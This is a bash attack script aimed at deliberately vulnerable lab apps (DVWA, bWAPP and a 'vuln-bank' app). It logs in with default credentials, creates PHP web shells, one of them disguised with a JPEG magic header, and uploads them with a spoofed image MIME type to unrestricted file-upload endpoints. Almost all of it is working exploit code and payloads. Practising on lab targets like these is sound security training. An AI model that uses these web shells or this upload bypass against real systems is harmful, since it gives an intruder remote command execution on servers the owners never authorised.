#!/usr/bin/env bash
# FileUpload — DVWA unrestricted upload + bWAPP unrestricted_file_upload
TARGET=${1:-192.0.2.141}

echo "[FileUpload] === DVWA ==="
DVWA_PORT=8081
# Login and establish session
curl -s -c /tmp/dvwa_upload.txt -b "security=low" \
  -X POST "http://$TARGET:$DVWA_PORT/dvwa/login.php" \
  -d "username=admin&password=password&Login=Login" -o /dev/null

# Verify session works
SESSION=$(grep PHPSESSID /tmp/dvwa_upload.txt | awk '{print $NF}')
echo "[FileUpload] Session: ${SESSION:0:20}..."

# Create webshell files
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
echo '<?php echo shell_exec($_REQUEST["c"]); ?>' > /tmp/shell2.php
printf '\xff\xd8\xff\xe0<?php system($_GET["cmd"]); ?>' > /tmp/shell_jpg.php

for shell in /tmp/shell.php /tmp/shell2.php /tmp/shell_jpg.php; do
  curl -s -b /tmp/dvwa_upload.txt -b "security=low" \
    -F "uploaded=@${shell};type=image/jpeg" \
    -F "Upload=Upload" \
    "http://$TARGET:$DVWA_PORT/dvwa/vulnerabilities/upload/" | \
    grep -o "succesfully uploaded\|hackable\|has been" | head -1
  sleep 0.3
done

echo "[FileUpload] === bWAPP ==="
BWAPP_PORT=8082
curl -s -c /tmp/bwapp_upload.txt -X POST "http://$TARGET:$BWAPP_PORT/login.php" \
  -d "login=bee&password=bug&security_level=0&form=submit" -o /dev/null

for shell in /tmp/shell.php /tmp/shell2.php; do
  curl -s -b /tmp/bwapp_upload.txt -b "security_level=0" \
    -F "file=@${shell};type=image/jpeg" \
    -F "MAX_FILE_SIZE=100000" \
    -F "form=upload" \
    "http://$TARGET:$BWAPP_PORT/unrestricted_file_upload.php" | \
    grep -oi "upload\|success\|hackable" | head -1
  sleep 0.3
done

echo "[FileUpload] === vuln-bank file upload ==="
BANK_PORT=8083
TOKEN=$(curl -s -X POST "http://$TARGET:$BANK_PORT/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)

curl -s -o /dev/null -w "[vuln-bank] upload → %{http_code}\n" \
  -X POST "http://$TARGET:$BANK_PORT/upload_profile_picture" \
  -H "Authorization: Bearer $TOKEN" \
  -F "profile_picture=@/tmp/shell.php;type=image/jpeg"

echo "[FileUpload] Complete"
